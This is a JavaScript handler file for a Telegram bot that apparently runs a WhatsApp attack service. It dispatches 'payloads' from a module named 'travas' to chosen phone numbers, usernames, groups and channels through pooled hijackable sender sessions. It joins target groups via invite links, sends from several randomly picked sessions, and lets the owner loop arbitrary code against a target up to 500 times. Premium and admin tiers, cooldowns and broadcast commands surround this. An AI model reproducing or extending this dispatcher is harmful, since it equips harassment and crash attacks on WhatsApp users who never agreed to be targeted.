import {
  OWNER_USERNAME,
  MENU_VIDEO_URL,
  MAX_PAIR_PER_USER,
  FORCE_JOIN_CHANNELS,
  BRANDING,
} from "../setting/config.js";
import travas from "./travas.js";
import { log } from "./logger.js";
import { createMenuModule } from "./menu.js";
import {
  isOwner,
  isAdmin,
  canUseBot,
  addAdmin,
  removeAdmin,
  getAdmins,
  addPremium,
  removePremium,
  getPremiums,
  parseDuration,
  formatDuration,
  setMode,
  getMode,
  getPairsForUser,
  addPairNumber,
  getAllPairs,
  removePairNumber,
  clearAllPairs,
  getUsers,
  removeUser,
  addUser,
  getBotsForUser,
  addBotEntry,
  removeBotEntry,
} from "../database.js";
import {
  initWhatsappForNumber,
  endWhatsappForNumber,
  clearAllSessions,
  getClient,
  waClients,
  clientKey,
  waitForPairSuccess as waitUntilOpen,
  sharedSessionKeyFromToken,
  describeWhatsappError,
} from "./whatsapp.js";
import { runTestFunc, resolveTestFuncTarget, extractQuotedCode } from "./testfunc.js";
import {
  resolveUsername,
  checkUsernameAvailability,
  setSessionUsername,
  setSessionUsernamePin,
  isValidUsername,
  resolveUsernameDirect // 👈 استيراد دالة البحث المباشر
} from "./username.js";

const pendingAction  = new Map(); 
const pairingLocks   = new Set(); 
const ownerActingAs  = new Map(); 

const cooldownMap = new Map();
const dailyUsageMap = new Map();
const blockedUsers = new Set();
let payloadCooldownMs = 30_000;
let dailyPayloadLimit = 10;
const BOT_START_TIME = Date.now();

export function registerBotHandlers(bot, opts = {}) {
  const isSubBot       = !!opts.isSubBot;
  const subBotOwnerId  = opts.subBotOwnerId ? String(opts.subBotOwnerId) : null;
  const subBotToken    = opts.subBotToken || null;

  const checkOwner = (uid) =>
    isSubBot ? String(uid) === subBotOwnerId : isOwner(uid);

  const sharedKey = isSubBot && subBotToken
    ? sharedSessionKeyFromToken(subBotToken)
    : null;

  const getSessionKey = (uid) => (isSubBot && sharedKey ? sharedKey : uid);

  const resolveSessionKey = (uid) => {
    if (!isSubBot && checkOwner(uid) && ownerActingAs.has(String(uid))) {
      return ownerActingAs.get(String(uid));
    }
    return getSessionKey(uid);
  };

  const dbScope    = isSubBot ? sharedKey : undefined;
  const checkAdmin = (id) => checkOwner(id) || isAdmin(id, dbScope);
  const checkAccess = (id) => checkOwner(id) || canUseBot(id, dbScope);

  function describeAssenderTarget(targetKey) {
    return String(targetKey).startsWith("sub_")
      ? `sub-bot sender(s) for \`${targetKey}\``
      : `user \`${targetKey}\`'s sender(s)`;
  }

  function normalizeAssenderTarget(arg) {
    const trimmed = String(arg || "").trim();
    if (!trimmed)                         return { action: "invalid" };
    if (trimmed.toLowerCase() === "off")  return { action: "off" };
    if (trimmed.startsWith("sub_"))       return { action: "target", targetKey: trimmed };
    if (trimmed.includes(":"))            return { action: "target", targetKey: sharedSessionKeyFromToken(trimmed) };
    const numericOnly = trimmed.replace(/[^0-9]/g, "");
    if (numericOnly && trimmed === numericOnly) return { action: "target", targetKey: trimmed };
    return { action: "invalid" };
  }

  const menu = createMenuModule(bot, {
    isSubBot,
    subBotOwnerId,
    OWNER_USERNAME,
    MENU_VIDEO_URL,
    BRANDING,
    FORCE_JOIN_CHANNELS,
    checkOwner,
  });

  const {
    sendStartMenu,
    sendActionMenu,
    sendAllMenu,
    sendMyInfoMenu,
    sendSXTable,
    isUserJoinedChannel,
    joinChannelKeyboard,
    botReply,
    botError,
    botSucces,
    botList,
    sendTextResult,
    streamBlocks,
  } = menu;

  function isOnCooldown(uid) {
    if (!cooldownMap.has(uid)) return false;
    return Date.now() - cooldownMap.get(uid) < payloadCooldownMs;
  }

  function cooldownRemaining(uid) {
    return Math.ceil(
      (payloadCooldownMs - (Date.now() - cooldownMap.get(uid))) / 1000,
    );
  }

  function stampCooldown(uid) {
    cooldownMap.set(uid, Date.now());
  }

  function getTodayKey() {
    return new Date().toDateString();
  }

  function getDailyCount(uid) {
    const entry = dailyUsageMap.get(uid);
    if (!entry || entry.date !== getTodayKey()) return 0;
    return entry.count;
  }

  function bumpDailyCount(uid) {
    const today = getTodayKey();
    const entry = dailyUsageMap.get(uid);
    const count = entry?.date === today ? entry.count + 1 : 1;
    dailyUsageMap.set(uid, { count, date: today });
  }

  function isOverLimit(uid) {
    if (dailyPayloadLimit <= 0) return false;
    return getDailyCount(uid) >= dailyPayloadLimit;
  }

  async function payloadGate(ctx, uid) {
    if (checkAdmin(uid)) return true;

    if (blockedUsers.has(uid)) {
      await botError(
        ctx,
        "You have been blocked from this system. Contact an admin.",
        "🚫  BLOCKED",
      );
      return false;
    }

    if (isOnCooldown(uid)) {
      const secs = cooldownRemaining(uid);
      const used = getDailyCount(uid);
      const cap  = dailyPayloadLimit > 0
        ? `${used} / ${dailyPayloadLimit}`
        : `${used} / ∞`;
      await botError(
        ctx,
        `Wait **${secs}s** before your next payload.\nToday's usage: ${cap}`,
        "⏳  COOLDOWN ACTIVE",
      );
      return false;
    }

    if (isOverLimit(uid)) {
      await botError(
        ctx,
        `You have reached the daily limit of **${dailyPayloadLimit}** payloads. Resets at midnight.`,
        "🚫  DAILY LIMIT REACHED",
      );
      return false;
    }

    stampCooldown(uid);
    bumpDailyCount(uid);
    return true;
  }

  async function travsssasRun(ctx, uid, args, command, type, func) {
    let target;

    if (type === "user") {
      const raw = args.join("").replace(/[^a-zA-Z0-9._]/g, "");
      if (!raw)
        return botError(ctx, `Usage: /${command} <number|username>`, "⚠️  INVALID FORMAT");

      // لو المستخدم كتب رقم عادي
      if (/^[0-9]+$/.test(raw)) {
        target = `${raw}@s.whatsapp.net`;
      } else {
        // لو المستخدم كتب يوزرنيم، بنجيب أي جلسة متاحة في البوت للبحث
        const allPairs = getAllPairs();
        let activeflixhx = null;
        for (const [ownerKey, numbers] of Object.entries(allPairs)) {
          for (const number of numbers) {
            const client = getClient(ownerKey, number);
            if (client?.flixhx && client.status === "open") {
              activeflixhx = client.flixhx;
              break;
            }
          }
          if (activeflixhx) break;
        }

        if (!activeflixhx) {
          return botError(ctx, "No active senders available in the bot to resolve username.", "⚠️  OFFLINE");
        }

        // البحث باستخدام دالة resolveUsernameDirect اللي بترجع الـ lid
        const res = await resolveUsernameDirect(activeflixhx, raw);
        if (!res || !res.jid) {
          return botError(ctx, `Username @${raw} not found.`, "❌  NOT FOUND");
        }
        target = res.jid; // هيرجع @lid زي ما هو
      }

    } else if (type === "group") {
      const link = args[0];
      if (!link)
        return botError(ctx, `Usage: /${command} <group link>`, "⚠️  INVALID FORMAT");

      const allPairs = getAllPairs();
      let activeflixhx = null;
      for (const [ownerKey, numbers] of Object.entries(allPairs)) {
        for (const number of numbers) {
          const client = getClient(ownerKey, number);
          if (client?.flixhx && client.status === "open") {
            activeflixhx = client.flixhx;
            break;
          }
        }
        if (activeflixhx) break;
      }
      
      if (!activeflixhx) return botError(ctx, "No active senders available.", "⚠️  OFFLINE");

      let invite;
      try {
        const code = link.split("chat.whatsapp.com/")[1];
        invite = code.split("?")[0];
        if (!invite) return botError(ctx, "Invalid group link.", "⚠️  ERROR");

        const result = await activeflixhx.groupAcceptInvite(invite);
        if (result) {
          target = result;
        } else {
          return botError(ctx, "Failed to join the group, or the sender is already a member.", "⚠️  ERROR");
        }
      } catch (err) {
        return botError(ctx, err.message, "❌  FAILED");
      }

    } else if (type === "channel") {
      const channelId = (args[0] || "").replace(/[^0-9]/g, "");
      if (!channelId)
        return botError(ctx, `Usage: /${command} <channel_id>`, "⚠️  INVALID FORMAT");
      target = `${channelId}@newsletter`;
    }

    // توزيع الأمر على جلسات البوت
    const myKey    = resolveSessionKey(uid);
    const allPairs = getAllPairs();

    const candidates = [];
    for (const [ownerKey, numbers] of Object.entries(allPairs)) {
      for (const number of numbers) {
        const client = getClient(ownerKey, number);
        if (client?.flixhx && client.status === "open") {
          candidates.push({ ownerKey, number, flixhx: client.flixhx });
        }
      }
    }

    if (!candidates.length)
      return botError(ctx, "No active senders available from any user.", "⚠️  OFFLINE");

    const picked = [...candidates].sort(() => Math.random() - 0.3).slice(0, 3);

    let successCount = 0;
    const errors = [];

    for (const { number, flixhx } of picked) {
      try {
        // بنبعت الـ target زي ما هو (بيكون @lid)
        await func(flixhx, target);
        successCount++;
      } catch (err) {
        errors.push(`${number}: ${err.message}`);
      }
    }

    if (successCount === 0) {
      return botError(
        ctx,
        `Failed with all ${picked.length} sessions.\n${errors.join("\n")}`,
        "❌  FAILED",
      );
    }

    await sendDoneCard(ctx, {
      command,
      target,
      type:    "multi",
      results: picked.map((p) => p.number),
    });
  }

  async function travasRun(ctx, uid, args, command, type, func) {
    let target;

    if (type === "user") {
      const raw = args.join("").replace(/[^a-zA-Z0-9._]/g, "");
      if (!raw)
        return botError(ctx, `Usage: /${command} <number|username>`, "⚠️  INVALID FORMAT");

      if (/^[0-9]+$/.test(raw)) {
        target = `${raw}@s.whatsapp.net`;
      } else {
        const sessionKey = resolveSessionKey(uid);
        const sessions = getPairsForUser(sessionKey);
        const active = sessions.find((n) => getClient(sessionKey, n)?.status === "open");
        
        if (!active) {
            return botError(ctx, "You need an active WhatsApp sender to resolve a username. Please /pair first.", "⚠️  OFFLINE");
        }

        const res = await resolveUsername(sessionKey, active, raw);
        if (!res.ok || !res.found?.jid) {
          return botError(ctx, `Username @${raw} not found.`, "❌  NOT FOUND");
        }
        target = res.found.jid;
      }

    } else if (type === "group") {
      const link = args[0];
      if (!link)
        return botError(ctx, `Usage: /${command} <group link>`, "⚠️  INVALID FORMAT");

      const sessionKey = resolveSessionKey(uid);
      const sessions   = getPairsForUser(sessionKey);
      const active     = sessions.find(
        (num) => getClient(sessionKey, num)?.status === "open",
      );
      if (!active)
        return botError(ctx, "No active sender is available.", "⚠️  OFFLINE");

      const flixhx = getClient(sessionKey, active).flixhx;
      let invite;
      try {
        const code = link.split("chat.whatsapp.com/")[1];
        invite = code.split("?")[0];
        if (!invite) return botError(ctx, "Invalid group link.", "⚠️  ERROR");

        const result = await flixhx.groupAcceptInvite(invite);
        if (result) {
          target = result;
        } else {
          return botError(ctx, "Failed to join the group, or the sender is already a member.", "⚠️  ERROR");
        }
      } catch (err) {
        return botError(ctx, err.message, "❌  FAILED");
      }

    } else if (type === "channel") {
      const channelId = (args[0] || "").replace(/[^0-9]/g, "");
      if (!channelId)
        return botError(ctx, `Usage: /${command} <channel_id>`, "⚠️  INVALID FORMAT");
      target = `${channelId}@newsletter`;
    }

    await actionSession(ctx, uid, resolveSessionKey(uid), target, func, command);
  }

  function buildPickerKeyboard(pending) {
    const { sessions, selected, storageKey } = pending;
    const rows = [];
    let row  = [];

    sessions.forEach((num, idx) => {
      const client = getClient(storageKey, num);
      const online = client?.flixhx && client.status === "open";
      const isSel  = selected.has(idx);
      const mark   = isSel ? "☑" : "☐";
      const dot    = online ? "🟢" : "🔴";
      row.push({
        text: `${mark} ${dot} ${num}`,
        callback_data: `sel_t_${idx}`,
        style: isSel ? "success" : (online ? "primary" : "danger"),
      });
      if (row.length === 2) {
        rows.push(row);
        row = [];
      }
    });
    if (row.length) rows.push(row);

    const onlineCount = sessions.filter(
      (n) => getClient(storageKey, n)?.status === "open",
    ).length;
    const selCount = selected.size;

    rows.push([
      {
        text: `✅  Confirm (${selCount} selected)`,
        callback_data: "sel_ok",
        style: selCount > 0 ? "success" : "danger",
      },
    ]);
    rows.push([
      {
        text: `📤  Send to All Online (${onlineCount})`,
        callback_data: "sel_all",
      },
    ]);
    rows.push([
      { text: "↩  Cancel", callback_data: "sel_cancel", style: "danger" },
    ]);

    return { inline_keyboard: rows };
  }

  function buildPickerBlocks(pending) {
    const { sessions, selected, storageKey, command } = pending;
    const onlineCount = sessions.filter(
      (n) => getClient(storageKey, n)?.status === "open",
    ).length;

    const cells = [
      [
        { text: "Sender", is_header: true, align: "center", valign: "middle" },
        { text: "Status", is_header: true, align: "center", valign: "middle" },
      ],
    ];
    sessions.forEach((num, idx) => {
      const client = getClient(storageKey, num);
      const online = client?.flixhx && client.status === "open";
      const isSel  = selected.has(idx);
      cells.push([
        { text: `${isSel ? "☑" : "☐"}  ${num}`, align: "left", valign: "middle" },
        { text: online ? "🟢 Online" : "🔴 Offline", align: "center", valign: "middle" },
      ]);
    });

    return [
      { type: "heading", text: "📱  Select Sender(s)", size: 1 },
      {
        type: "paragraph",
        text: [
          "Tap a sender to toggle it. Then press ",
          { type: "bold", text: "Confirm" },
          " to dispatch.\n",
        ],
      },
      { type: "divider" },
      { type: "table", cells, is_bordered: true, is_striped: true },
      { type: "divider" },
      {
        type: "paragraph",
        text: [
          { type: "italic", text: `◈  Command: /${command}  ·  ${selected.size}/${sessions.length} selected  ·  ${onlineCount} online` },
        ],
      },
    ];
  }

  async function refreshPicker(ctx, uid) {
    const pending = pendingAction.get(uid);
    if (!pending) {
      await ctx.editMessageReplyMarkup({ reply_markup: { inline_keyboard: [] } }).catch(() => {});
      return;
    }
    await ctx.editMessageReplyMarkup({
      reply_markup: buildPickerKeyboard(pending),
    }).catch(() => {});
  }

  async function showSenderPicker(ctx, uid, payload) {
    const onlineCount = payload.sessions.filter(
      (n) => getClient(payload.storageKey, n)?.status === "open",
    ).length;

    pendingAction.set(uid, payload);

    await streamBlocks(ctx, buildPickerBlocks(payload), {
      reply_markup: buildPickerKeyboard(payload),
      totalDurationMs: 800,
      maxSteps: 2,
    });
  }

  async function actionSession(ctx, realUid, storageKey, target, func, command) {
    const sessions = getPairsForUser(storageKey);
    if (!sessions.length)
      return botError(ctx, "No sender is configured yet.", "⚠️  NO SESSION");

    if (sessions.length === 1) {
      const number = sessions[0];
      const client = getClient(storageKey, number);
      if (!client?.flixhx || client.status !== "open")
        return botError(ctx, `Session ${number} is offline.`, "⚠️  SESSION OFFLINE");

      await sendDoneCard(ctx, { command, target, type: "single", results: [number] });
      func(client.flixhx, target).catch((err) => {
        log.error(`Execution failed | ${command} | ${describeWhatsappError(err)}`);
      });
      return;
    }

    await showSenderPicker(ctx, realUid, {
      kind:       "payload",
      func,
      target,
      storageKey,
      command,
      sessions,
      selected:   new Set(),
    });
  }

  async function sendDoneCard(ctx, { command, target, type = "single", results = [] }) {
    const cells = [
      [
        { text: "Field", is_header: true, align: "center", valign: "middle" },
        { text: "Value", is_header: true, align: "center", valign: "middle" },
      ],
      [
        { text: "Command", align: "left", valign: "middle" },
        { text: `/${command}`, align: "left", valign: "middle" },
      ],
      [
        { text: "Target", align: "left", valign: "middle" },
        { text: target, align: "left", valign: "middle" },
      ],
      [
        { text: "Senders", align: "left", valign: "middle" },
        { text: `${results.length}`, align: "left", valign: "middle" },
      ],
      [
        { text: "Status", align: "left", valign: "middle" },
        { text: "✅  Dispatched", align: "left", valign: "middle" },
      ],
    ];

    if (results.length) {
      results.forEach((num) => {
        cells.push([
          { text: "Sender", align: "left", valign: "middle" },
          { text: num, align: "left", valign: "middle" },
        ]);
      });
    }

    const blocks = [
      { type: "heading", text: "⚡  PAYLOAD DISPATCHED", size: 1 },
      {
        type: "paragraph",
        text: [
          "The payload was dispatched to the target. ",
          { type: "italic", text: "Processing continues in the background." },
        ],
      },
      { type: "divider" },
      { type: "table", cells, is_bordered: true, is_striped: true },
    ];

    const keyboard = {
      inline_keyboard: [[{ text: "↩  Back", callback_data: "back_menu" }]],
    };

    return streamBlocks(ctx, blocks, {
      reply_markup: keyboard,
      totalDurationMs: 600,
      maxSteps: 2,
    });
  }

  async function testfuncHandler(ctx, uid, args) {
    if (!checkOwner(uid))
      return botError(ctx, "Owner only.", "🔒  ACCESS DENIED");

    const rawArgs = args.join(" ").trim();
    let targetArg = "";
    let loop = 1;

    if (rawArgs) {
      const parts = rawArgs.split(",").map((s) => s.trim());
      targetArg = parts[0] || "";
      if (parts[1]) loop = Math.max(1, Math.min(500, parseInt(parts[1], 10) || 1));
    }

    let source = null;
    try {
      source = await extractQuotedCode(ctx);
    } catch (err) {
      return botError(ctx, String(err.message || err), "❌  SOURCE ERROR");
    }
    if (!source || !source.code) {
      return botError(
        ctx,
        "Reply to a TEXT message or a .js/.txt/.json document containing your code.",
        "⚠️  NO SOURCE",
      );
    }

    const storageKey = resolveSessionKey(uid);
    const sessions   = getPairsForUser(storageKey);
    if (!sessions.length)
      return botError(ctx, "No sender is configured yet.", "⚠️  NO SESSION");

    const firstOnline = sessions.find(
      (n) => getClient(storageKey, n)?.status === "open",
    );
    if (!firstOnline)
      return botError(ctx, "No online sender available.", "⚠️  SESSION OFFLINE");

    let target;
    try {
      target = await resolveTestFuncTarget(
        getClient(storageKey, firstOnline).flixhx,
        targetArg,
        ctx,
      );
    } catch (err) {
      return botError(ctx, `Target error: ${err.message}`, "❌  TARGET ERROR");
    }

    const payload = {
      kind:       "testfunc",
      storageKey,
      command:    "testfunc",
      target,
      sessions,
      selected:   new Set(),
      testfunc:   {
        code:       source.code,
        fnName:     source.fnName || null,
        sourceName: source.sourceName || "quoted text",
        loop,
        delayMs:    350,
      },
    };

    if (sessions.length === 1) {
      const number = sessions[0];
      const client = getClient(storageKey, number);
      if (!client?.flixhx || client.status !== "open")
        return botError(ctx, `Session ${number} is offline.`, "⚠️  SESSION OFFLINE");

      await sendDoneCard(ctx, {
        command: "testfunc",
        target,
        type: "single",
        results: [number],
      });
      runTestFunc(client.flixhx, target, payload.testfunc).catch((err) => {
        log.error(`testfunc failed | ${err.message}`);
      });
      return;
    }

    await showSenderPicker(ctx, uid, payload);
  }

  bot.on("message:text", async (ctx) => {
    const text = ctx.message.text.trim();
    if (!text.startsWith("/")) return;

    const [cmdRaw, ...args] = text.split(/\s+/);
    const command = cmdRaw.slice(1).toLowerCase();
    const uid     = String(ctx.from.id);

    if (!isSubBot) addUser(uid);

    if (!isSubBot && !checkOwner(uid)) {
      const joined = await isUserJoinedChannel(uid);
      if (!joined) {
        await botReply(
          ctx,
          "⛔  ACCESS DENIED\n",
          [
            ["Gate",   "🔒 Locked"],
            ["Reason", "You must join the required channel first"],
            ["Action", "Join then tap Verify Access"],
          ],
          joinChannelKeyboard(),
        );
        return;
      }
    }

    if (!checkAdmin(uid) && blockedUsers.has(uid)) {
      return botError(
        ctx,
        "You have been blocked from this system. Contact an admin.",
        "🚫  BLOCKED",
      );
    }

    switch (command) {
      case "start":   return void (await sendStartMenu(ctx));
      case "action":  return void (await sendActionMenu(ctx));
      case "menu":    return void (await sendAllMenu(ctx));
      case "myinfo":  return void (await sendMyInfoMenu(ctx));

      case "ping": {
        const latencyMs = Date.now() - ctx.message.date * 1000;
        const uptime    = formatDuration(Date.now() - BOT_START_TIME);
        await botReply(ctx, "🏓  PONG\n", [
          ["Signal",  "◉  Online"],
          ["Latency", `${latencyMs} ms`],
          ["Uptime",  uptime],
        ]);
        break;
      }

      case "stats": {
        if (!checkOwner(uid)) return botError(ctx, "Owner only.");

        const totalUsers    = getUsers().length;
        const totalPremiums = getPremiums(dbScope).length;
        const totalAdmins   = getAdmins(dbScope).length;
        const totalBlocked  = blockedUsers.size;
        const uptime        = formatDuration(Date.now() - BOT_START_TIME);

        let activeSessions = 0;
        let totalSessions  = 0;
        for (const [userId, numbers] of Object.entries(getAllPairs())) {
          for (const number of numbers) {
            totalSessions++;
            const client = getClient(userId, number);
            if (client?.status === "open") activeSessions++;
          }
        }

        await botReply(
          ctx,
          `${BRANDING.emoji}  ${BRANDING.name}  ·  SYSTEM STATS\n`,
          [
            ["Total Operators",   totalUsers],
            ["Premium",           totalPremiums],
            ["Admins",            totalAdmins],
            ["Blocked Users",     totalBlocked],
            ["Sessions  (active)", `${activeSessions} / ${totalSessions}`],
            ["Node Mode",         getMode(dbScope) === "public" ? "◉  Public" : "◈  Private"],
            ["Node Type",         isSubBot ? "Sub-Node" : "Master Node"],
            ["Uptime",            uptime],
            ["Payload Cooldown",  payloadCooldownMs > 0 ? `${payloadCooldownMs / 1000}s` : "Off"],
            ["Daily Limit",       dailyPayloadLimit > 0 ? `${dailyPayloadLimit} / day` : "Unlimited"],
          ],
        );
        break;
      }

      case "setcooldown": {
        if (!checkOwner(uid)) return botError(ctx, "Owner only.");
        const secs = parseInt(args[0], 10);
        if (isNaN(secs) || secs < 0)
          return botError(ctx, "Usage: /setcooldown <seconds>  (0 = disable cooldown)", "⚠️  INVALID FORMAT");
        payloadCooldownMs = secs * 1000;
        await botSucces(ctx,
          secs === 0
            ? "Payload cooldown disabled. Users can fire back-to-back."
            : `Payload cooldown set to ${secs}s per user. Admins and owner are exempt.`);
        break;
      }

      case "setlimit": {
        if (!checkOwner(uid)) return botError(ctx, "Owner only.");
        const n = parseInt(args[0], 10);
        if (isNaN(n) || n < 0)
          return botError(ctx, "Usage: /setlimit <number>  (0 = unlimited)", "⚠️  INVALID FORMAT");
        dailyPayloadLimit = n;
        await botSucces(ctx,
          n === 0
            ? "Daily payload limit removed. Users have unlimited daily usage."
            : `Daily payload limit set to ${n} per user. Resets at midnight. Admins and owner are exempt.`);
        break;
      }

      case "kick": {
        if (!checkAdmin(uid)) return botError(ctx, "Admins and the owner only.");
        const target = args[0];
        if (!target) return botError(ctx, "Usage: /kick <user_id>", "⚠️  INVALID FORMAT");
        if (checkOwner(target)) return botError(ctx, "You cannot block the owner.", "⛔  FORBIDDEN");
        blockedUsers.add(String(target));
        await botSucces(ctx, `User ${target} has been blocked from the system.`);
        break;
      }

      case "unkick": {
        if (!checkAdmin(uid)) return botError(ctx, "Admins and the owner only.");
        const target = args[0];
        if (!target) return botError(ctx, "Usage: /unkick <user_id>", "⚠️  INVALID FORMAT");
        if (!blockedUsers.has(String(target)))
          return botError(ctx, `User ${target} is not currently blocked.`);
        blockedUsers.delete(String(target));
        await botSucces(ctx, `User ${target} has been unblocked.`);
        break;
      }

      case "announce": {
        if (!checkAdmin(uid)) return botError(ctx, "Admins and the owner only.");
        if (isSubBot)
          return botError(ctx, "This feature is only available on the main bot.", "⚠️  NOT AVAILABLE");

        const text = args.join(" ");
        if (!text) return botError(ctx, "Usage: /announce <message>", "⚠️  INVALID FORMAT");

        const users = getUsers();
        if (!users.length) return botError(ctx, "No users have been recorded yet.", "⚠️  EMPTY");

        const wait = await botReply(ctx, "📡  BROADCASTING ANNOUNCEMENT", [
          ["Progress", `Transmitting to ${users.length} operators...`],
        ]);

        let success = 0, failed = 0, cleaned = 0;

        const announceBlocks = [
          { type: "heading", text: `${BRANDING.emoji}  ${BRANDING.name}  ·  ANNOUNCEMENT\n`, size: 1 },
          { type: "divider" },
          { type: "paragraph", text },
          { type: "divider" },
          { type: "paragraph", text: [{ type: "italic", text: `◈  Broadcast by ${BRANDING.name} administration.` }] },
        ];

        for (const targetId of users) {
          try {
            await bot.api.raw.sendRichMessage({
              chat_id: targetId,
              rich_message: { blocks: announceBlocks },
            });
            success++;
          } catch (err) {
            failed++;
            const code = err?.error_code;
            const desc = String(err?.description || err?.message || "");
            if (code === 403 || /blocked|chat not found|deactivated|kicked/i.test(desc)) {
              removeUser(targetId); cleaned++;
            }
          }
          await new Promise((r) => setTimeout(r, 120));
        }

        await ctx.api.deleteMessage(ctx.chat.id, wait.message_id).catch(() => {});
        await botReply(ctx, "✅  ANNOUNCEMENT SENT", [
          ["Total",     users.length],
          ["Delivered", "🟢  " + success],
          ["Failed",    "🔴  " + failed],
          ["Cleaned",   cleaned],
        ]);
        break;
      }

      case "addprem": {
        if (!checkAdmin(uid)) return botError(ctx, "Admins and the owner only.");
        const raw = args.join(" ");
        const [target, durasiRaw] = raw.split(",").map((s) => s?.trim());
        if (!target)
          return botError(ctx,
            "Usage: /addprem <user_id>,<duration>\nExample: /addprem 12345,1d\nUnits: m h d w mo y  |  Use 0 for permanent.",
            "⚠️  INVALID FORMAT");

        let durationMs = null;
        if (durasiRaw) {
          const parsed = parseDuration(durasiRaw);
          if (parsed === undefined)
            return botError(ctx, "Invalid duration. Use 1d, 12h, 30m, 2w, 1mo, 1y, or 0 for permanent.", "⚠️  INVALID FORMAT");
          durationMs = parsed;
        }

        const entry = addPremium(target, durationMs, dbScope);
        await botSucces(ctx,
          `${target} added as premium${isSubBot ? " (this bot only)" : ""}.\nDuration: ${entry.expiresAt ? formatDuration(entry.expiresAt - Date.now()) : "Permanent"}`);
        break;
      }

      case "delprem": {
        if (!checkAdmin(uid)) return botError(ctx, "Admins and the owner only.");
        const target = args[0];
        if (!target) return botError(ctx, "Usage: /delprem <user_id>", "⚠️  INVALID FORMAT");
        removePremium(target, dbScope);
        await botSucces(ctx, `${target} removed from premium.`);
        break;
      }

      case "listprem": {
        if (!checkAdmin(uid)) return botError(ctx, "Admins and the owner only.");
        const premiums = getPremiums(dbScope);
        const items = premiums.map((e) => {
          const remaining = e.expiresAt ? formatDuration(e.expiresAt - Date.now()) : "Permanent";
          return `${e.id} — ${remaining}`;
        });
        await botList(ctx, `💎  ${BRANDING.name}  ·  PREMIUM ROSTER`, items, "No premium users.");
        break;
      }

      case "addadmin": {
        if (!checkOwner(uid)) return botError(ctx, "Owner only.");
        const raw = args.join(" ");
        const [target, durasiRaw] = raw.split(",").map((s) => s?.trim());
        if (!target)
          return botError(ctx,
            "Usage: /addadmin <user_id>,<duration>\nExample: /addadmin 12345,1d\nUnits: m h d w mo y  |  Use 0 for permanent.",
            "⚠️  INVALID FORMAT");

        let durationMs = null;
        if (durasiRaw) {
          const parsed = parseDuration(durasiRaw);
          if (parsed === undefined)
            return botError(ctx, "Invalid duration. Use 1d, 12h, 30m, 2w, 1mo, 1y, or 0 for permanent.", "⚠️  INVALID FORMAT");
          durationMs = parsed;
        }

        const entry = addAdmin(target, durationMs, dbScope);
        await botSucces(ctx,
          `${target} promoted to admin${isSubBot ? " (this bot only)" : ""}.\nDuration: ${entry?.expiresAt ? formatDuration(entry.expiresAt - Date.now()) : "Permanent"}`);
        break;
      }

      case "deladmin": {
        if (!checkOwner(uid)) return botError(ctx, "Owner only.");
        const target = args[0];
        if (!target) return botError(ctx, "Usage: /deladmin <user_id>", "⚠️  INVALID FORMAT");
        removeAdmin(target, dbScope);
        await botSucces(ctx, `${target} demoted from admin.`);
        break;
      }

      case "listadmin": {
        if (!checkOwner(uid)) return botError(ctx, "Owner only.");
        const admins = getAdmins(dbScope);
        const items = admins.map((e) => {
          if (typeof e === "string") return `${e} — Permanent`;
          const remaining = e.expiresAt ? formatDuration(e.expiresAt - Date.now()) : "Permanent";
          return `${e.id} — ${remaining}`;
        });
        await botList(ctx, `🛡️  ${BRANDING.name}  ·  ADMIN ROSTER`, items, "No admins yet.");
        break;
      }

      case "mode": {
        if (!checkOwner(uid)) return botError(ctx, "Owner only.");
        const target = (args[0] || "").toLowerCase();
        const mode   = target.startsWith("priv") ? "private"
                     : target.startsWith("pub")  ? "public"
                     : null;
        if (!mode) return botError(ctx, "Usage: /mode <private|public>", "⚠️  INVALID FORMAT");
        setMode(mode, dbScope);
        await botSucces(ctx, `Bot mode changed to ${mode}.`);
        break;
      }

      case "bc": {
        if (isSubBot) return botError(ctx, "Main bot only.", "⚠️  NOT AVAILABLE");
        if (!checkAdmin(uid)) return botError(ctx, "Admins and the owner only.");

        const users = getUsers();
        if (!users.length) return botError(ctx, "No users recorded yet.", "⚠️  EMPTY");

        const replied = ctx.message.reply_to_message;
        const textArg = args.join(" ");
        if (!replied && !textArg)
          return botError(ctx, "/bc <text>  or reply to a message and send /bc", "⚠️  INVALID FORMAT");

        const wait = await botReply(ctx, "📤  BROADCASTING", [
          ["Progress", `Sending to ${users.length} users...`],
        ]);

        let success = 0, failed = 0, cleaned = 0;
        for (const targetId of users) {
          try {
            if (replied) {
              await ctx.api.copyMessage(targetId, ctx.chat.id, replied.message_id);
            } else {
              await ctx.api.sendMessage(targetId, textArg);
            }
            success++;
          } catch (err) {
            failed++;
            const code = err?.error_code;
            const desc = String(err?.description || err?.message || "");
            if (code === 403 || /blocked|chat not found|deactivated|kicked/i.test(desc)) {
              removeUser(targetId); cleaned++;
            }
          }
          await new Promise((r) => setTimeout(r, 100));
        }

        await ctx.api.deleteMessage(ctx.chat.id, wait.message_id).catch(() => {});
        await botReply(ctx, "✅  BROADCAST COMPLETE", [
          ["Total",         users.length],
          ["Delivered",     "🟢  " + success],
          ["Failed",        "🔴  " + failed],
          ["Users Cleaned", cleaned],
        ]);
        break;
      }

      case "addbot": {
        if (isSubBot) return botError(ctx, "Main bot only.", "⚠️  NOT AVAILABLE");
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");

        const raw = args.join(" ");
        const [token, ownerId] = raw.split(",").map((s) => s?.trim());
        if (!token || !ownerId)
          return botError(ctx, "Usage: /addbot <token>,<owner_id>", "⚠️  INVALID FORMAT");

        const { startDeployedBot, describeDeployError } = await import("./deploy.js");
        const added = addBotEntry(uid, token, ownerId);
        if (!added) return botError(ctx, "This token has already been deployed by you.");

        const wait = await botReply(ctx, "⏳  DEPLOYING", [["Status", "Activating the new node..."]]);
        try {
          await startDeployedBot(token, ownerId, uid);
          await ctx.api.deleteMessage(ctx.chat.id, wait.message_id).catch(() => {});
          await botSucces(ctx,
            `Node deployed with owner ID ${ownerId}.\nThis node has completely separate admin, premium, and mode settings.`,
            "✅  NODE DEPLOYED");
        } catch (err) {
          removeBotEntry(uid, token);
          await ctx.api.deleteMessage(ctx.chat.id, wait.message_id).catch(() => {});
          await botError(ctx, describeDeployError(err), "❌  DEPLOY FAILED");
        }
        break;
      }

      case "delbot": {
        if (isSubBot) return botError(ctx, "Main bot only.", "⚠️  NOT AVAILABLE");
        const token = args[0];
        if (!token) return botError(ctx, "Usage: /delbot <token>", "⚠️  INVALID FORMAT");
        const myBots = getBotsForUser(uid);
        if (!myBots.some((b) => b.token === token))
          return botError(ctx, "This token does not belong to you or was not found.");
        const { stopDeployedBot } = await import("./deploy.js");
        await stopDeployedBot(token);
        removeBotEntry(uid, token);
        await botSucces(ctx, "Node stopped and removed successfully.");
        break;
      }

      case "listbot": {
